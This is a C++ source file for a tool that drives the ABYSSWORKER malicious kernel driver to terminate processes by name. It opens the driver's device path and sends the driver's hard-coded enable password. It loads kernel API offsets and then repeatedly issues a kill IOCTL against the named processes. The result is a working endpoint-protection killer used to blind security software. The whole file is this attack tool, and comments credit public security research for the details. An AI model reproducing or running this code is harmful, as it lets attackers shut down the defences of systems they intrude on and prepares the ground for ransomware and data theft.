#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <string.h>

namespace {
    // ABYSSWORKER (MEDUSA family, ex-POORTRY).
    // Verified against: https://www.elastic.co/security-labs/abyssworker
    // and the public client https://github.com/elastic/labs-releases/tree/main/tools/abyssworker/client
    constexpr DWORD IOCTL_ENABLE = 0x222080;
    constexpr DWORD IOCTL_LOAD_API = 0x2220C0;
    constexpr DWORD IOCTL_KILL_PROCESS = 0x222144;
    constexpr const wchar_t* DRIVER_PATH = L"\\\\.\\fqg0Et4KlNt4t4s1JT";

    // Enable password: driver compares the UTF-16 input verbatim (0x222080).
    constexpr const wchar_t DRIVER_PASSWORD[] =
        L"7N6bCAoECbItsUR5-h4Rp2nkQxybfKb0F-wgbJGHGh20pWUuN1-ZxfXdiOYps6HTp0X";

    // struct_433_t / struct_435_t layout of the "load API" handler (full mode):
    // 1024 slots of { uint64 rva; char name[256]; } + uint32 length.
    constexpr size_t AM_NAME_LENGTH = 256;
    constexpr size_t AM_ARRAY_LENGTH = 1024;

    struct ApiEntry {
        uint64_t rva;
        char name[AM_NAME_LENGTH];
    };
    struct ApiMapping {
        ApiEntry array[AM_ARRAY_LENGTH];
        uint32_t length;
    };

    // Full-mode kernel API mapping (25 functions), RVAs as published by Elastic
    // for the reference sample smuol.sys (Windows 10 22H2 19045.4651).
    struct ApiDef {
        uint64_t rva;
        const char* name;
    };
    const ApiDef API_DEFS[25] = {
        { 0xCEC620, "PspLoadImageNotifyRoutine" },
        { 0xCEC220, "PspCreateThreadNotifyRoutine" },
        { 0xCEC420, "PspCreateProcessNotifyRoutine" },
        { 0xC484D0, "CallbackListHead" },
        { 0x796EB8, "PspSetCreateProcessNotifyRoutine" },
        { 0x6C0590, "PspTerminateThreadByPointer" },
        { 0x7105F8, "PsTerminateProcess" },
        { 0x338E50, "IopInvalidDeviceRequest" },
        { 0x000A1D0, "ClassGlobalDispatch" },
        { 0x0009070, "NtfsFsdRead" },
        { 0x001AF50, "NtfsFsdWrite" },
        { 0x004A460, "NtfsFsdLockControl" },
        { 0x00E1B30, "NtfsFsdDirectoryControl" },
        { 0x00EAF50, "NtfsFsdClose" },
        { 0x00EB8F0, "NtfsFsdCleanup" },
        { 0x00EBD90, "NtfsFsdCreate" },
        { 0x00ECE50, "NtfsFsdDispatchWait" },
        { 0x00ECEB0, "NtfsFsdDispatchSwitch" },
        { 0x0151B50, "NtfsFsdDispatch" },
        { 0x01544A0, "NtfsFsdFlushBuffers" },
        { 0x010DD40, "NtfsFsdDeviceControl" },
        { 0x010DEC0, "NtfsFsdFileSystemControl" },
        { 0x0120940, "NtfsFsdSetInformation" },
        { 0x0162C70, "NtfsFsdPnp" },
        { 0x0250060, "NtfsFsdShutdown" },
    };

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;


    HANDLE hDevice = CreateFileW(DRIVER_PATH, GENERIC_READ | GENERIC_WRITE,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    DWORD bytesReturned;

    // Init 1/2: enable the driver — send the password (UTF-16, NUL-terminated)
    // via 0x222080; a wrong password leaves the enable flag unset and all
    // other handlers fail.
    if (!DeviceIoControl(hDevice, IOCTL_ENABLE,
                         (void*)DRIVER_PASSWORD, sizeof(DRIVER_PASSWORD),
                         nullptr, 0, &bytesReturned, nullptr)) {
        printf("[-] Enable IOCTL 0x222080 failed. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Driver enabled (password accepted).\n");

    // Init 2/2: load the kernel API in full mode via 0x2220C0 — struct_433_t
    // with the 25 RVA/name pairs. The kill handler relies on PsTerminateProcess
    // loaded here, so this must succeed before any 0x222144.
    static ApiMapping apiMapping;  // zero-initialized, kept out of the stack (~264 KB)
    for (size_t i = 0; i < sizeof(API_DEFS) / sizeof(API_DEFS[0]); ++i) {
        apiMapping.array[i].rva = API_DEFS[i].rva;
        strncpy_s(apiMapping.array[i].name, AM_NAME_LENGTH, API_DEFS[i].name, _TRUNCATE);
    }
    apiMapping.length = sizeof(API_DEFS) / sizeof(API_DEFS[0]);

    if (!DeviceIoControl(hDevice, IOCTL_LOAD_API,
                         &apiMapping, sizeof(apiMapping),
                         nullptr, 0, &bytesReturned, nullptr)) {
        printf("[-] Load API IOCTL 0x2220C0 failed. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Driver API loaded (full mode, %u functions).\n", apiMapping.length);

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Sending IOCTL 0x222144 to terminate PID %lu...\n", pid);

            DWORD pid32 = pid;
            BOOL success = DeviceIoControl(hDevice, IOCTL_KILL_PROCESS,
                                           &pid32, sizeof(pid32),
                                           nullptr, 0,
                                           &bytesReturned, nullptr);

            if (!success) {
                printf("[-] DeviceIoControl failed for PID %lu. Error: %lu\n", pid, GetLastError());
            } else {
                printf("[+] Success! IOCTL sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
